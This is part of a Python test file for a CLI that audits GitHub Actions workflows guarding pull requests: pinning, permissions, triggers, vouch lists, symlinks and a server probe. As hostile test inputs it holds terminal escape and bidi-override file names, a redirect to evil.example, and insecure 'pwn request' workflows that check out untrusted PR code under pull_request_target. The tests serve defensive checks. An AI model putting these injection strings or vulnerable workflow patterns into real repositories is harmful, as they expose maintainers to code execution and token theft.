        self.assertEqual({x['status'] for x in r['checks']}, {'pass'})

    def test_tag_pinned_repo_is_a_warning_with_the_exact_commit_to_pin(self):
        self.assertEqual(_cli(['gate', 'init', '--write'], self.dir)[0], 0)
        code, r, _ = self.report()
        self.assertEqual([code, r['grade']], [0, 'needs_attention'])
        pin = [c for c in r['checks'] if c['id'] == 'workflow.pin'][0]
        self.assertEqual(pin['status'], 'warn')
        self.assertIn(f'fitzss/valun-open@v{__version__} is a tag pin', pin['detail'])
        self.assertIn('uses: fitzss/valun-open@cbfa875021e3a5c1a0e04d39e005b30b78fbb218 # v0.9.29', pin['detail'])
        self.assertEqual(r['next_commands'], ['valun gate init --action-sha cbfa875021e3a5c1a0e04d39e005b30b78fbb218 --write'])
        perms = [c for c in r['checks'] if c['id'] == 'workflow.permissions'][0]
        self.assertEqual([perms['status'], perms['detail']], ['pass', "contents: read, pull-requests: write (the workflow's "
                                                                      'permissions): write only to post the sticky comment'])
        # Following the suggestion makes it healthy.
        self.assertEqual(_cli(['gate', 'init', '--action-sha', SHA_0918, '--write'], self.dir)[0], 0)
        self.assertEqual(self.report()[1]['grade'], 'healthy')

    def test_vouched_td_the_action_would_refuse_fails_and_unwired_lists_warn(self):
        Path(self.dir, '.github', 'workflows').mkdir(parents=True)
        Path(self.dir, 'VOUCHED.td').write_bytes('mitchellh\n'.encode('utf-16'))
        self.assertEqual(_cli(['gate', 'init', '--read-only', '--vouch-file', 'VOUCHED.td', '--write'], self.dir)[0], 0)
        code, r, _ = self.report()
        self.assertEqual([code, r['grade'], r['vouched_td']['status']], [1, 'misconfigured', 'utf16'])
        Path(self.dir, 'VOUCHED.td').write_bytes(b'#' * 262_145)
        code, r, _ = self.report()
        check = [c for c in r['checks'] if c['id'] == 'vouched_td'][0]
        self.assertEqual([code, check['status']], [1, 'fail'])
        self.assertIn('is 262,145 bytes, over the 262,144-byte limit: the Action refuses it (exit 2, vouch_file_too_large)',
                      check['detail'])
        Path(self.dir, 'VOUCHED.td').write_bytes(b'ok\xff\n')
        self.assertEqual(self.report()[1]['vouched_td']['status'], 'invalid_utf8')
        Path(self.dir, 'VOUCHED.td').write_text('x\n' * 10_001, encoding='utf-8')
        self.assertEqual([self.report()[0], self.report()[1]['vouched_td']['status']], [1, 'too_large'])
        # A list the workflow does not read is a warning, with the command that wires it.
        os.remove(os.path.join(self.dir, 'VOUCHED.td'))
        self.assertEqual(_cli(['gate', 'init', '--read-only', '--write'], self.dir)[0], 0)
        Path(self.dir, 'VOUCHED.td').write_text('mitchellh\n', encoding='utf-8')
        code, r, _ = self.report()
        check = [c for c in r['checks'] if c['id'] == 'vouched_td'][0]
        self.assertEqual([code, r['grade'], check['status']], [0, 'needs_attention', 'warn'])
        self.assertIn('no fitzss/valun-open step reads it (vouch-file)', check['detail'])
        self.assertEqual(r['next_commands'], ['valun gate init --read-only --write'])

    def test_permissions_and_triggers_are_least_privilege(self):
        wf = Path(self.dir, '.github', 'workflows')
        wf.mkdir(parents=True)
        cases = [
            ('permissions: write-all', 'fail', "permissions: write-all (the workflow's permissions) gives the gate's token write access"),
            ('permissions:\n  contents: write\n  pull-requests: write', 'fail', 'contents: write is more than the gate needs'),
            ('', 'warn', 'no permissions block'),
            ('permissions:\n  contents: read\n  pull-requests: read', 'warn', "post-comment is 'true' but the token cannot write"),
        ]
        for perms, status, needle in cases:
            (wf / 'g.yml').write_text(f"on: pull_request_target\n{perms}\njobs:\n  g:\n    steps:\n"
                                      f"      - uses: fitzss/valun-open@{SHA_0918}\n        with:\n          post-comment: 'true'\n",
                                      encoding='utf-8')
            code, r, _ = self.report()
            check = [c for c in r['checks'] if c['id'] == 'workflow.permissions'][0]
            self.assertEqual([check['status'], code], [status, 1 if status == 'fail' else 0], perms)
            self.assertIn(needle, check['detail'])
        (wf / 'g.yml').write_text(f"on: pull_request_target\npermissions:\n  contents: read\njobs:\n  g:\n    steps:\n"
                                  "      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
                                  f"      - uses: fitzss/valun-open@{SHA_0918}\n", encoding='utf-8')
        code, r, _ = self.report()
        trigger = [c for c in r['checks'] if c['id'] == 'workflow.trigger'][0]
        self.assertEqual([code, trigger['status']], [1, 'fail'])
        self.assertIn('a pwn request', trigger['detail'])

    def test_flags_and_sanitized_terminal_output(self):
        for args in (['--bogus'], ['--offline', '--server', 'https://valun.tech'], ['--server', 'http://evil.example'],
                     ['--server', 'https://valun.tech/path'], ['--cwd', os.path.join(self.dir, 'missing')], ['--cwd']):
            code, _, _ = self.doctor(*args)
            self.assertEqual(code, 2, args)
        self.assertEqual(self.doctor('--offline')[0], 0)
        hostile = '.github/workflows/' + ESC + '[2J' + ESC + ']8;;https://evil.example' + BEL + 'x' + RLO + '.yml'
        report = vgh.gate_doctor_report(repo='acme/widgets', repo_source='git_remote', workflows=[
            {'path': hostile, 'text': f'on: pull_request\njobs:\n  j' + ESC + 'x:\n    steps:\n      - uses: fitzss/valun-open@v0.9.18\n'},
            {'path': hostile + '2', 'skipped': 'symlink'}])
        text = vgh.format_gate_doctor_terminal(report)
        for raw in (ESC, BEL, RLO, chr(0x9B)):
            self.assertNotIn(raw, text)
            self.assertNotIn(raw, json.dumps(report, ensure_ascii=False))
        self.assertIn('[U+202E]', text)

    def test_a_linked_github_folder_is_not_read(self):
        outside = os.path.join(self._tmp.name, 'outside')
        os.makedirs(os.path.join(outside, 'workflows'))
        Path(outside, 'workflows', 'g.yml').write_text(f'on: pull_request\npermissions: write-all\njobs:\n  g:\n    steps:\n'
                                                       f'      - uses: fitzss/valun-open@{SHA_0918}\n', encoding='utf-8')
        Path(outside, 'VOUCHED.td').write_text('mitchellh\n', encoding='utf-8')
        Path(outside, 'CODEOWNERS').write_text('* @alice\n', encoding='utf-8')
        _dir_link_or_skip(self, outside, os.path.join(self.dir, '.github'))
        code, r, _ = self.report()
        self.assertEqual(code, 0)       # the write-all workflow behind the link was never read, so nothing fails
        self.assertEqual([(c['path'], c['detail']) for c in r['checks'] if c['id'] == 'workflow.file'],
                         [('.github/workflows', 'is a symbolic link: not read here')])
        self.assertEqual([r['workflows'], r['vouched_td']['status'], r['codeowners']['status']], [[], 'symlink', 'symlink'])

    def test_a_symlinked_vouched_td_is_not_read(self):
        Path(self.dir, 'real.td').write_text('mitchellh\n', encoding='utf-8')
        _symlink_or_skip(self, os.path.join(self.dir, 'real.td'), os.path.join(self.dir, 'VOUCHED.td'))
        code, r, _ = self.report()
        self.assertEqual([code, r['vouched_td']['status']], [0, 'symlink'])

    def test_python_and_javascript_doctors_agree_byte_for_byte(self):
        scenarios = []
        uninit = os.path.join(self._tmp.name, 'uninit')
        os.mkdir(uninit)
        _git_repo(uninit, 'git@github.com:Acme/Uninit.git')
        scenarios.append(uninit)
        clean = os.path.join(self._tmp.name, 'clean')
        os.mkdir(clean)
        _git_repo(clean)
        Path(clean, '.github').mkdir()
        Path(clean, '.github', 'VOUCHED.td').write_text('mitchellh\n-badguy\nzed' + chr(0x200B) + 'x\n', encoding='utf-8')
        Path(clean, 'CODEOWNERS').write_text('* @alice\n', encoding='utf-8')
        _cli(['gate', 'init', '--read-only', '--write'], clean)
        scenarios.append(clean)
        tagged = os.path.join(self._tmp.name, 'tagged')
        os.mkdir(tagged)
        _git_repo(tagged, 'https://gitlab.com/acme/widgets.git')
        _cli(['gate', 'init', '--repo', 'acme/widgets', '--write'], tagged)
        Path(tagged, '.github', 'workflows', 'other.yaml').write_text(
            '"on": [pull_request]\njobs:\n  x:\n    permissions: {contents: read, issues: write}\n    steps:\n'
            '    - uses: FitzSS/Valun-Open@main\n      with: {post-comment: "true"}\n', encoding='utf-8')
        scenarios.append(tagged)
        for where in scenarios:
            for args in (['gate', 'doctor', '--json'], ['gate', 'doctor']):
                js = _node_cli(args, where)
                code, out, _ = _cli(args, where)
                self.assertEqual(code, js['code'], (where, args))
                self.assertEqual(out.rstrip('\n'), js['out'], (where, args))


class _InfoHandler(http.server.BaseHTTPRequestHandler):
    routes = {}

    def do_GET(self):  # noqa: N802 - the http.server API
        status, headers, body = self.routes.get(self.path, (404, {}, b'{}'))
        self.send_response(status)
        for k, v in headers.items():
            self.send_header(k, v)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class Wave76GateDoctorServerProbeTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        _git_repo(self._tmp.name)
        self.server = http.server.ThreadingHTTPServer(('127.0.0.1', 0), _InfoHandler)
        self.addCleanup(self.server.server_close)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.addCleanup(self.server.shutdown)
        self.origin = f'http://127.0.0.1:{self.server.server_address[1]}'

    def probe(self, route):
        _InfoHandler.routes = {'/pilot/v1/info': route}
        code, out, err = _cli(['gate', 'doctor', '--json', '--server', self.origin + '/'], self._tmp.name)
        self.assertEqual(code, 0, err)
        return json.loads(out)['server']

    def test_one_bounded_probe_of_pilot_info(self):
        ok = self.probe((200, {'Content-Type': 'application/json'},
                         json.dumps({'network': 'valun-testnet-1', 'build': 'abc1234', 'extra': 'x' * 100}).encode()))
        self.assertEqual(ok, {'origin': self.origin, 'reachable': True, 'http_status': 200, 'network': 'valun-testnet-1',
                              'build': 'abc1234', 'error': None})
        self.assertEqual(self.probe((302, {'Location': 'https://evil.example/'}, b''))['error'], 'redirect_refused')
        self.assertEqual(self.probe((503, {}, b'{}'))['error'], 'http_503')
        self.assertEqual(self.probe((200, {}, b'{' + b' ' * 262_144 + b'}'))['error'], 'too_large')
        bad = self.probe((200, {}, json.dumps({'network': 'Bad Net!', 'build': '<b>'}).encode()))
        self.assertEqual([bad['reachable'], bad['network'], bad['build']], [True, None, None])
        js = _node_cli(['gate', 'doctor', '--json', '--server', self.origin], self._tmp.name)
        _InfoHandler.routes = {'/pilot/v1/info': (200, {}, json.dumps({'network': 'valun-testnet-1'}).encode())}
        js = _node_cli(['gate', 'doctor', '--json', '--server', self.origin], self._tmp.name)
        code, out, _ = _cli(['gate', 'doctor', '--json', '--server', self.origin], self._tmp.name)
        self.assertEqual([code, out.rstrip('\n')], [js['code'], js['out']])


class Wave76ScorecardParityTests(unittest.TestCase):
    def test_javascript_renders_the_same_scorecard(self):
        cards = [{}, {'repo': 'acme/repo', 'pr_number': 7, 'title': HOSTILE_TITLE, 'author': 'a|b', 'head_sha': HEAD,
                      'decision': 'needs_endorsement_or_bond', 'check_passes': True, 'comment_status': 'skipped_readonly_token',
                      'slop': {'detected': False, 'score': 0, 'reasons': []},
                      'xray': {'overall_verdict': 'clean', 'risk_grade': 'A', 'risk_score': 0, 'signal_count': 0,
                               'rules_checked': 14, 'signals': [], 'secret_findings': [], 'hunk_problems': []},
                      'standing': {'bond_action': 'bond_or_vouch_required', 'scope_reasons': ['touches_vouch_list']},
                      'vouch_td': {'file': '.github/VOUCHED.td', 'ref': 'main', 'fetch': 'loaded', 'status': 'unlisted',
                                   'vouched_count': 1, 'denounced_count': 0, 'list_sha256': 'ab' * 32},
                      'vouch_command': f'/valun vouch {HEAD}', 'gate_sha256': 'cd' * 32, 'diff_sha256': 'ef' * 32}]
        code = ("import fs from 'node:fs';"
                "import {pathToFileURL} from 'node:url';"
                "const {renderGateScorecardMarkdown} = await import(pathToFileURL(process.env.VALUN_W76_GH).href);"
                "const cards = JSON.parse(fs.readFileSync(0, 'utf8'));"
                "process.stdout.write(JSON.stringify(cards.map(renderGateScorecardMarkdown)));")
        r = subprocess.run(['node', '--input-type=module', '-e', code], input=json.dumps(cards), capture_output=True,
                           text=True, encoding='utf-8', env={**os.environ, 'VALUN_W76_GH': str(ROOT / 'js' / 'src' / 'gh.js')})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(json.loads(r.stdout), [vgh.render_gate_scorecard_markdown(c) for c in cards])


class Wave76SourceHygieneTests(unittest.TestCase):
    def test_no_bidi_controls_or_line_separators_in_the_changed_sources(self):
        # Trojan Source bidi controls, and U+2028 / U+2029 (which end a JavaScript regular expression literal).
        hidden = re.compile('[' + chr(0x2028) + chr(0x2029) + chr(0x202A) + '-' + chr(0x202E) + chr(0x2066) + '-' + chr(0x2069) + ']')
        for rel in ('python/src/valun/gh.py', 'python/src/valun/gate.py', 'python/src/valun/cli.py', 'scripts/gh_action_runner.py',
                    'js/src/gh.js', 'js/src/gate.js', 'js/src/cli.js', 'action.yml', __file__):
            text = (ROOT / rel).read_text(encoding='utf-8') if not os.path.isabs(rel) else Path(rel).read_text(encoding='utf-8')
            self.assertIsNone(hidden.search(text), rel)
        self.assertTrue(Path(__file__).read_text(encoding='utf-8').isascii())

    def test_action_yml_declares_security_grade_and_keeps_inputs_in_env(self):
        text = (ROOT / 'action.yml').read_text(encoding='utf-8')
        self.assertRegex(text, r'(?m)^  security-grade:\n    description: .+\n    value: \$\{\{ steps\.valun\.outputs\.security-grade \}\}$')
        self.assertRegex(text, r'(?m)^  security-verdict:\n    description: .+\n    value: \$\{\{ steps\.valun\.outputs\.security-verdict \}\}$')
        self.assertEqual(len(re.findall(r"default: '\d+\.\d+\.\d+'", text)), 1)

    def test_w76_rt_hardening_bypass_regressions(self):
        # M1: a short SHA in /valun vouch is refused as one (W78-RT M2: as the GitBills App refuses it), never read as a login.
        self.assertEqual(runner._parse_vouch_command('/valun vouch 0123456789ab'), {'invalid': 'vouch_sha_not_full', 'brand': 'valun'})
        # M2 + M3 + M4 + L6: pwn-request variants, CR-only YAML, flow permissions, imposter SHA, custom token.
        bad_workflows = [
            f'on: pull_request_target\npermissions:\n  contents: read\njobs:\n  g:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{{{ github.event.pull_request.merge_commit_sha }}}}\n      - uses: fitzss/valun-open@{SHA_0918}\n',
            f'on: pull_request_target\npermissions:\n  contents: read\njobs:\n  other:\n    steps:\n      - run: gh pr checkout 1\n  g:\n    steps:\n      - uses: fitzss/valun-open@{SHA_0918}\n',
            f'on: {{pull_request_target: {{types: [opened]}}}}\npermissions:\n  contents: read\njobs:\n  g:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{{{ github.event.pull_request.head.sha }}}}\n      - uses: fitzss/valun-open@{SHA_0918}\n',
            f'on: pull_request_target\rpermissions: write-all\rjobs:\r  g:\r    steps:\r      - uses: fitzss/valun-open@{SHA_0918}\r',
        ]
        for wf_text in bad_workflows:
            rep = vgh.gate_doctor_report(repo='acme/widgets', repo_source='git_remote',
                                         workflows=[{'path': '.github/workflows/g.yml', 'text': wf_text}])
            self.assertEqual(rep['grade'], 'misconfigured', wf_text)
        warn_workflows = [
            f'on: pull_request_target\npermissions:\n  contents:\n    write\njobs:\n  g:\n    steps:\n      - uses: fitzss/valun-open@{SHA_0918}\n',
            f"on: pull_request\npermissions:\n  contents: read\n  pull-requests: read\njobs:\n  g:\n    steps:\n      - uses: fitzss/valun-open@{'d' * 40} # v0.9.18\n",
            f'on: pull_request\npermissions:\n  contents: read\n  pull-requests: read\njobs:\n  g:\n    steps:\n      - uses: fitzss/valun-open@{SHA_0918} # v0.9.17\n',
            f'on: pull_request\npermissions:\n  contents: read\n  pull-requests: read\njobs:\n  g:\n    steps:\n      - uses: fitzss/valun-open@{SHA_0918}\n        with:\n          github-token: ${{{{ secrets.ADMIN_PAT }}}}\n',
        ]
        for wf_text in warn_workflows:
            rep = vgh.gate_doctor_report(repo='acme/widgets', repo_source='git_remote',
                                         workflows=[{'path': '.github/workflows/g.yml', 'text': wf_text}])
            self.assertEqual(rep['grade'], 'needs_attention', wf_text)


if __name__ == '__main__':
    unittest.main()
